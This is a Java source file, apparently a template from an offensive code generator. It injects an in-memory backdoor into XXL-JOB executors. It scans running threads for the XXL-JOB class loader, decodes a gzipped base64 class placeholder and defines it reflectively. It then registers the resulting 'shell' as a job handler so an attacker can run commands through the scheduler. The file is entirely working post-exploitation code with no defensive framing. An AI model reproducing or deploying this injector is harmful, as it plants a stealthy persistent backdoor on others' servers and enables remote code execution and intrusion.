package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.Constructor;
import java.lang.reflect.Method;
import java.util.Base64;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class XxlJobHandlerInjector {

    private static String msg = "";
    private static boolean ok = false;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public XxlJobHandlerInjector() {
        if (ok) {
            return;
        }
        try {
            msg = inject() ? "[*] xxl-job handler ready" : "[-] XxlJobExecutor not found";
        } catch (Throwable t) {
            msg = "[-] xxl-job inject failed: " + t.getClass().getName() + ": " + t.getMessage();
        }
        ok = true;
    }

    public String toString() {
        return msg;
    }

    public boolean inject() throws Exception {
        ClassLoader cl = findXxlJobClassLoader();
        if (cl == null) {
            return false;
        }
        Class<?> executorCls = Class.forName("com.xxl.job.core.executor.XxlJobExecutor", false, cl);
        Class<?> iJobHandlerCls = Class.forName("com.xxl.job.core.handler.IJobHandler", false, cl);
        Class<?> methodJobHandlerCls = Class.forName("com.xxl.job.core.handler.impl.MethodJobHandler", false, cl);

        Object shell = loadShell(cl);
        Method shellMethod;
        boolean zeroArg = hasZeroArgExecute(iJobHandlerCls);
        if (zeroArg) {
            shellMethod = shell.getClass().getMethod("execute", new Class[0]);
        } else {
            shellMethod = shell.getClass().getMethod("execute", new Class[]{String.class});
        }

        Constructor<?> ctor = methodJobHandlerCls.getConstructor(
                new Class[]{Object.class, Method.class, Method.class, Method.class});
        Object methodJobHandler = ctor.newInstance(new Object[]{shell, shellMethod, null, null});

        String handlerName = sanitizeHandlerName(getUrlPattern());
        Method regist = executorCls.getMethod("registJobHandler", new Class[]{String.class, iJobHandlerCls});
        regist.invoke(null, new Object[]{handlerName, methodJobHandler});
        return true;
    }

    private static boolean hasZeroArgExecute(Class<?> iJobHandlerCls) {
        try {
            iJobHandlerCls.getDeclaredMethod("execute", new Class[0]);
            return true;
        } catch (NoSuchMethodException ignored) {
            return false;
        }
    }

    private static String sanitizeHandlerName(String raw) {
        if (raw == null || raw.length() == 0 || "/*".equals(raw) || "{{urlPattern}}".equals(raw)) {
            return "nooneJobHandler";
        }
        String s = raw.startsWith("/") ? raw.substring(1) : raw;
        return s.length() == 0 ? "nooneJobHandler" : s;
    }

    private ClassLoader findXxlJobClassLoader() {
        ClassLoader ctx = Thread.currentThread().getContextClassLoader();
        if (hasXxlJob(ctx)) return ctx;
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread t : threads) {
            if (t == null) continue;
            if (hasXxlJob(t.getContextClassLoader())) return t.getContextClassLoader();
            if (hasXxlJob(t.getClass().getClassLoader())) return t.getClass().getClassLoader();
        }
        if (hasXxlJob(getClass().getClassLoader())) return getClass().getClassLoader();
        return null;
    }

    private static boolean hasXxlJob(ClassLoader cl) {
        if (cl == null) return false;
        try {
            Class.forName("com.xxl.job.core.executor.XxlJobExecutor", false, cl);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private Object loadShell(ClassLoader cl) throws Exception {
        Class<?> clazz;
        try {
            clazz = cl.loadClass(getClassName());
        } catch (Throwable ignored) {
            byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
            Method defineClass = ClassLoader.class.getDeclaredMethod(
                    "defineClass", new Class[]{byte[].class, Integer.TYPE, Integer.TYPE});
            defineClass.setAccessible(true);
            clazz = (Class<?>) defineClass.invoke(cl, new Object[]{raw, Integer.valueOf(0), Integer.valueOf(raw.length)});
        }
        return clazz.newInstance();
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }
}
